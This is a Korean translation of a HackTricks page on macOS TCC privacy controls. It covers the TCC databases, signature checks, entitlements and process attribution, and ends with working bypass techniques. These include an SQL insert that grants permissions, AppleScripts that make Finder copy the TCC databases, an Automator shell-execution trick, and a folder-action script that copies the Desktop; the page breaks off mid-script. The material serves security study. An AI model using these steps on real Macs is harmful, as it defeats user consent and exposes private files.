# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**기본 정보**

**TCC(투명성, 동의 및 제어)** 는 애플리케이션 권한을 규제하는 보안 프로토콜입니다. 주요 역할은 **위치 서비스, 연락처, 사진, 마이크, 카메라, 손쉬운 사용 및 전체 디스크 접근**과 같은 민감한 기능을 보호하는 것입니다. 앱이 이러한 요소에 접근하도록 허용하기 전에 명시적인 사용자 동의를 요구함으로써 TCC는 개인정보 보호와 데이터에 대한 사용자 제어를 강화합니다.

애플리케이션이 보호된 기능에 대한 접근을 요청할 때 사용자는 TCC를 접하게 됩니다. 사용자가 **접근을 허용하거나 거부**할 수 있는 안내 메시지를 통해 이를 확인할 수 있습니다. 또한 TCC는 **파일을 애플리케이션으로 끌어다 놓기**와 같은 직접적인 사용자 동작을 통해 특정 파일에 대한 접근 권한을 부여할 수 있어, 애플리케이션이 명시적으로 허용된 항목에만 접근하도록 합니다.

![TCC 안내 메시지 예시](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC**는 `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd`에 있는 **데몬**이 처리하며, `/System/Library/LaunchDaemons/com.apple.tccd.system.plist`에서 설정됩니다(mach 서비스 `com.apple.tccd.system` 등록).

로그인한 각 사용자마다 `/System/Library/LaunchAgents/com.apple.tccd.plist`에 정의된 **사용자 모드 tccd**가 실행되며, mach 서비스 `com.apple.tccd`와 `com.apple.usernotifications.delegate.com.apple.tccd`를 등록합니다.

여기에서 시스템 및 사용자로 실행 중인 tccd를 확인할 수 있습니다:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

권한은 상위 애플리케이션에서 **상속되며** , **권한**은 **번들 ID**와 **개발자 ID**를 기준으로 **추적됩니다** .

### <span class="translation-source-anchor" id="tcc-databases"></span>TCC 데이터베이스

허용 및 거부 항목은 다음과 같은 TCC 데이터베이스에 저장됩니다:

- 시스템 전체 데이터베이스는 **`/Library/Application Support/com.apple.TCC/TCC.db`** 에 있습니다.
  - 이 데이터베이스는 **SIP로 보호되므로**, SIP를 우회해야만 쓸 수 있습니다.
- 사용자별 설정을 저장하는 사용자 TCC 데이터베이스는 **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** 입니다.
  - 이 데이터베이스는 보호되므로 전체 디스크 접근 권한과 같은 높은 TCC 권한이 있는 프로세스만 쓸 수 있습니다(단, SIP로 보호되지는 않습니다).

> [!WARNING]
> 앞서 언급한 데이터베이스는 **읽기 접근도 TCC로 보호**됩니다. 따라서 TCC 권한이 있는 프로세스가 아닌 경우 일반 사용자 TCC 데이터베이스를 **읽을 수 없습니다** .
>
> 그러나 이러한 높은 권한(예: **FDA** 또는 **`kTCCServiceEndpointSecurityClient`**)을 가진 프로세스는 사용자 TCC 데이터베이스에 쓸 수 있다는 점에 유의하세요.

- **`/var/db/locationd/clients.plist`** 에는 **위치 서비스에 접근**하도록 허용된 클라이언트를 나타내는 **세 번째** TCC 데이터베이스가 있습니다.
- **`/Library/Application Support/com.apple.TCC/REG.db`** 에는 등록된 TCC 데이터베이스 경로가 기록됩니다. 등록되지 않은 경우, 심어 둔 사용자 데이터베이스가 거부될 수 있습니다. 이 경로를 안다고 해서 두 데이터베이스 중 어느 쪽에든 접근할 수 있는 것은 아닙니다.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** 에는 관리형 개인정보 보호 정책 제어(PPPC) 결정이 포함됩니다. 앱에 관리형 허용 설정이 있지만 일반 `access` 행에 나타나지 않는 경우 이를 확인하세요.<sup>[[7]](#references)</sup>
- SIP으로 보호되지만 누구나 읽을 수 있는 파일 **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`** 은 TCC 예외가 필요한 애플리케이션의 허용 목록입니다.

> [!TIP]
> **iOS**의 TCC 데이터베이스는 **`/private/var/mobile/Library/TCC/TCC.db`** 에 있습니다.

> [!TIP]
> **알림 센터 UI**에서는 **시스템 TCC 데이터베이스를 변경**할 수 있습니다.
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> 그러나 사용자는 명령줄 유틸리티 **`tccutil`** 로 **규칙을 재설정**할 수 있습니다. 문서화된 조회 작업은 없습니다.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>데이터베이스 조회

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> 두 데이터베이스를 모두 확인하면 앱에 허용된 권한, 거부된 권한, 또는 아직 권한이 없어 앱이 요청하게 될 권한을 확인할 수 있습니다.

- **`service`** 는 TCC **권한**을 문자열로 나타낸 것입니다.
- **`client`** 는 권한이 부여된 앱의 **번들 ID** 또는 **바이너리 경로**입니다.
- **`client_type`** 은 번들 식별자(0)인지 절대 경로(1)인지를 나타냅니다.

<details>

<summary>절대 경로인 경우 실행하는 방법</summary>

다음과 같은 plist를 사용해 **`launctl load you_bin.plist`** 를 실행하면 됩니다.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** 에는 거부됨(0), 알 수 없음(1), 허용됨(2), 제한됨(3) 등의 값이 올 수 있습니다.
- **`auth_reason`** 에는 다음 값이 올 수 있습니다. 오류(1), 사용자 동의(2), 사용자 설정(3), 시스템 설정(4), 서비스 정책(5), MDM 정책(6), 재정의 정책(7), 사용 목적 문자열 누락(8), 프롬프트 시간 초과(9), 사전 확인 알 수 없음(10), 권한 부여됨(11), 앱 유형 정책(12)
- **csreq** 필드는 실행할 바이너리를 확인하고 TCC 권한을 부여하는 방법을 나타냅니다.

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- 표의 **다른 필드**에 대한 자세한 내용은 [**이 블로그 게시물을 확인하세요**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

`System Preferences --> Security & Privacy --> Privacy --> Files and Folders`의 앱에 **이미 부여된 권한**도 확인할 수 있습니다.

> [!TIP]
> 사용자는 **`tccutil`** 로 규칙을 **재설정**할 수 있지만, 권한 부여 내역을 조회하려면 데이터베이스를 직접 살펴봐야 합니다.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>TCC 권한 재설정

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Apple 이벤트의 발신자 및 대상 권한 부여 확인

자동화 권한은 **발신자에서 대상으로** 이루어지는 결정이며, 모든 앱을 제어할 수 있는 권한은 아닙니다. 사용자 데이터베이스에 접근할 수 있다면, 아래의 [Apple 이벤트](macos-apple-events.md) 또는 Finder 작업을 시도하기 전에 허용된 발신자/대상 쌍을 열거하세요. `csreq`는 발신자를 식별하고 `indirect_object_code_identity`는 대상을 식별합니다. null이 아닌 각 블롭은 위의 `csreq` 방법으로 디코딩하세요.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>TCC 서명 확인

TCC **데이터베이스**에는 애플리케이션의 **번들 ID**가 저장되어 있지만, 권한 사용을 요청하는 앱이 올바른 앱인지 **확인하기 위해** **서명**에 관한 **정보**도 **저장**합니다.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> 따라서 같은 이름과 번들 ID를 사용하는 다른 애플리케이션은 다른 앱에 부여된 권한에 접근할 수 없습니다.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>엔타이틀먼트 및 TCC 권한

TCC 권한 부여가 **앱 샌드박스** 제한을 무효화하지는 않습니다. 샌드박스가 적용된 카메라 클라이언트에는 `com.apple.security.device.camera`가 필요합니다. Apple은 Hardened Runtime 앱에도 이 기능을 제공합니다. 두 엔타이틀먼트 모두 별도의 사용자 동의 메시지를 우회하지 않습니다. 샌드박스 엔타이틀먼트를 샌드박스가 적용되지 않은 모든 프로세스에 무조건 필요한 전제 조건으로 간주하지 마세요. 요청이 실패하면 실행 파일의 엔타이틀먼트와 권한을 요청하는 앱을 모두 확인하세요.<sup>[[8]](#references)[[9]](#references)</sup>

엔타이틀먼트는 plist 파일이며 코드 서명의 일부라는 점에 유의하세요. 코드 서명에서 특수 슬롯으로 추가 해시되며, 커널 코드에서 커널을 통해 쿼리하거나 사용자 모드 코드에서 `csops(#169)` 또는 `csops_audittoken(#170)`을 사용해 쿼리할 수 있습니다.

하지만 앱이 **~/Desktop** , **~/Downloads** 및 `~/Desktop` 같은 `~/Downloads`에 `~/Documents`하는 데는 특정 **엔타이틀먼트**가 **필요하지 않습니다.** 시스템이 투명하게 접근을 처리하고 필요에 따라 사용자에게 **메시지를 표시**합니다.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Apple 앱은 **메시지를 표시하지 않습니다.** 해당 앱의 **엔타이틀먼트** 목록에는 **미리 부여된 권한**이 포함되어 있으므로 **팝업이 표시되지 않으며**, **또한** 어떤 **TCC 데이터베이스**에도 표시되지 않습니다. 예를 들면:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

이렇게 하면 캘린더가 사용자에게 미리 알림, 캘린더 및 주소록에 대한 접근을 요청하지 않습니다.

> [!TIP]
> 엔타이틀먼트에 관한 공식 문서 외에도 엔타이틀먼트에 대한 흥미로운 비공식**정보를** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)에서 찾을 수 있습니다.

일부 TCC 권한은 다음과 같습니다. kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... 전체 목록을 정의한 공개 자료는 없지만, [**알려진 항목 목록**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service)을 확인할 수 있습니다.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>보호되지 않는 민감한 위치

- $HOME(자체)
- $HOME/.ssh, $HOME/.aws 등
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>사용자 의도 / com.apple.macl

앞서 언급했듯이, 파일을 앱으로 드래그\&앤 드롭하여 **앱에 파일 접근 권한을 부여할** 수 있습니다. 이 접근 권한은 어떤 TCC 데이터베이스에도 기록되지 않고, 파일의 **확장** **속성으로** 저장됩니다. 이 속성에는 허용된 앱의 UUID가 **저장됩니다.** <sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> 흥미롭게도 **`com.apple.macl`** 속성은 tccd가 아니라 **샌드박스**에서 관리합니다.
>
> 컴퓨터에서 앱의 UUID를 허용하는 파일을 다른 컴퓨터로 옮기면, 같은 앱이라도 UID가 달라지므로 해당 앱에 접근 권한이 부여되지 않는다는 점에도 유의하세요.

확장 속성 `com.apple.macl`은 **다른 확장 속성처럼 지울 수 없습니다.** **SIP로 보호되기 때문입니다.** 하지만 [**이 게시물에서 설명한 것처럼**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), 파일을 **압축하고** **삭제한** 다음 **압축을 풀면** 비활성화할 수 있습니다.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>XNU 책임 프로세스 메커니즘

macOS/iOS에서 **책임 프로세스** 메커니즘은 **TCC(투명성, 동의 및 제어)** 프레임워크와 기타 보안 시스템이 하위 프로세스의 연쇄를 거치더라도 어떤 프로세스가 궁극적으로 작업을 수행할 책임이 있는지 추적하는 데 사용하는 핵심 보안 기능입니다.

TCC가 권한(예: 카메라, 마이크, 위치)을 확인할 때 요청을 보내는 즉각적인 프로세스를 항상 확인하는 것은 아닙니다. 대신 실제 요청이 보조 프로세스나 데몬에서 오더라도 작업을 시작한 GUI 애플리케이션을 주로 가리키는 **책임 프로세스**를 확인합니다.

요청의 실제 귀속 대상 앱을 확인하려면 보호된 작업을 수행하는 동안 TCC의 `AttributionChain` 메시지를 스트리밍하세요. API 호출을 했다는 이유만으로 보조 실행 파일에 권한을 부여하는 것보다 이 방법이 더 신뢰할 수 있습니다. 보고된 ID를 관련 `access` 행의 번들 ID 또는 경로 및 서명 요구 사항과 비교하세요.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>책임 프로세스가 설정되는 방식</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>프로세스 구조 필드

XNU의 각 프로세스에는 두 개의 주요 UUID 식별자가 있습니다.

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: 프로세스 자체의 UUID(Mach-O 바이너리의 `LC_UUID` 로드 명령에서 가져옴)
- **`p_responsible_pid`**: 책임 프로세스의 PID
- **`p_responsible_uuid`**: 책임 프로세스의 UUID(해당 프로세스가 종료된 뒤에도 유지됨)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>책임 프로세스가 설정되는 방식

1. **프로세스 생성 중(Fork)**

`fork()` 또는 `posix_spawn()`을 통해 새 프로세스가 생성되면 책임 프로세스는 부모 프로세스에서 상속됩니다(`exec()` 시스템 호출은 기존 `proc` 구조체를 재사용하므로 이 단계는 다시 수행되지 않습니다).

**위치**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**주요 사항:**
- 자식 프로세스는 부모의 `p_responsible_pid`를 **상속합니다.**
- 이로 인해 프로세스 계층 구조를 따라 **책임의 연쇄**가 형성됩니다.
- 책임 프로세스는 일반적으로 원래의 GUI 애플리케이션을 가리킵니다.

2. **핵심 함수: `proc_set_responsible_pid()`**

**위치**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**이 함수의 역할:**
1. 대상 프로세스에서 **책임 PID를 설정합니다**
2. `proc_find()`를 사용해 **책임 프로세스를 조회합니다** (참조 횟수 증가)
3. 책임 프로세스의 `p_uuid`를 대상 프로세스의 `p_responsible_uuid`로 **UUID를 복사합니다**
4. `proc_rele()`로 **참조를 해제합니다** (참조 횟수 감소)

3. **PID와 UUID를 모두 저장하는 이유는?**

이중 저장 방식은 중요한 문제를 해결합니다:

| 필드 | 용도 | 문제 | 해결책 |
|-------|---------|---------|----------|
| `p_responsible_pid` | 현재 프로세스 빠르게 조회 | 프로세스가 종료된 뒤 PID가 재사용될 수 있음 | 활성 프로세스 조회에 사용 |
| `p_responsible_uuid` | 지속적인 식별 | 프로세스 종료 후에도 유지됨 | 보안 검사 및 감사에 사용 |

**문제**: 자식 프로세스보다 책임 프로세스가 먼저 종료되면, 해당 PID가 재활용되어 완전히 다른 프로세스에 할당될 수 있습니다.

**해결책**: UUID는 변경되지 않으며, 책임이 있던 특정 바이너리가 종료된 후에도 이를 고유하게 식별합니다.

### <span class="translation-source-anchor" id="process-creation-flow"></span>프로세스 생성 흐름

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>UUID 출처: LC_UUID 로드 명령

`p_uuid`에 저장된 UUID는 **Mach-O 실행 파일의 `LC_UUID` 로드 명령**에서 가져옵니다:

1. **컴파일 시점**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **실행 시간**

**위치**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **프로세스 구조체에 저장됨**

**위치**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**위치**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>TCC 권한 상승 및 우회

### <span class="translation-source-anchor" id="insert-into-tcc"></span>TCC에 삽입하기

어떤 시점에 TCC 데이터베이스에 대한 쓰기 권한을 얻었다면, 다음과 같은 방법으로 항목을 추가할 수 있습니다(주석은 제거하세요):

<details>

<summary>TCC 삽입 예시</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>TCC 페이로드

TCC 권한이 있는 앱 내부에 침투했다면, 악용할 수 있는 TCC 페이로드는 다음 페이지를 확인하세요:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="apple-events"></span>Apple 이벤트

Apple 이벤트에 대해 알아보려면 다음을 참조하세요:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>자동화(Finder)에서 FDA로\*

Automation 권한의 TCC 이름은 **`kTCCServiceAppleEvents`**\
입니다. 이 특정 TCC 권한은 TCC 데이터베이스에서 **관리할 수 있는 애플리케이션**도 지정합니다(따라서 이 권한으로 모든 항목을 관리할 수 있는 것은 아닙니다).

**Finder**는 **항상 FDA를 가진** 애플리케이션입니다(UI에 표시되지 않더라도). 따라서 Finder에 대한 **자동화** 권한이 있으면, 그 권한을 악용해 **Finder가 특정 작업을 수행하게 할** 수 있습니다.\
이 경우 앱에는 **`com.apple.Finder`** 에 대한 권한 **`kTCCServiceAppleEvents`** 이 필요합니다.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

보고된 쓰기 변형 방법은 Finder로 향하는 자동화 경로를 사용할 수 있을 때 Finder가 사용자의 **`com.apple.TCC` 디렉터리 이름을 바꾸도록** 하는 것입니다. 그런 다음 이름이 바뀐 경로의 데이터베이스를 스테이징 디렉터리에 복사해 수정한 뒤, 다시 복사하고 디렉터리 이름을 원래대로 되돌렸습니다. 새 `kTCCServiceAppleEvents` 행에는 전송 바이너리와 Finder **모두**가 코드 요구사항과 함께 지정되어야 합니다. 대상의 신원을 지정하지 않고 전송자만 허용하는 것은 같은 의미가 아닙니다. 이 기법은 경로에 따라 달라지므로, Finder 자동화만으로 임의의 데이터베이스 쓰기가 가능하다고 가정하지 말고 대상 macOS 버전에서 확인하세요.<sup>[[11]](#references)</sup>

> [!WARNING]
> 이 권한을 사용하면 **Finder에 TCC로 제한된 폴더에 접근해 파일을 가져오도록 요청**할 수 있지만, 제가 아는 한 Finder가 FDA 접근 권한을 완전히 악용하도록 **임의의 코드를 실행하게 할 수는 없습니다** .
>
> 따라서 FDA의 모든 기능을 악용할 수는 없습니다.

Finder에 대한 자동화 권한을 얻기 위한 TCC 프롬프트는 다음과 같습니다:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> **Automator** 앱에는 TCC 권한 **`kTCCServiceAppleEvents`** 가 있으므로 Finder와 같은 **모든 앱을 제어할 수 있다**는 점에 유의하세요. 따라서 Automator를 제어할 권한이 있으면 아래와 같은 코드로 **Finder**도 제어할 수 있습니다:

<details>

<summary>Automator 내부에서 셸 실행</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

**스크립트 편집기 앱**도 마찬가지로 Finder를 제어할 수 있지만, AppleScript를 사용해서 스크립트를 실행하도록 강제할 수는 없습니다.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>일부 TCC 권한에 대한 자동화(SE)

**System Events는 폴더 동작을 만들 수 있으며, 폴더 동작은 일부 TCC 폴더** (데스크탑, 문서 및 다운로드)에 접근할 수 있으므로 다음과 같은 스크립트를 사용해 이 동작을 악용할 수 있습니다:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

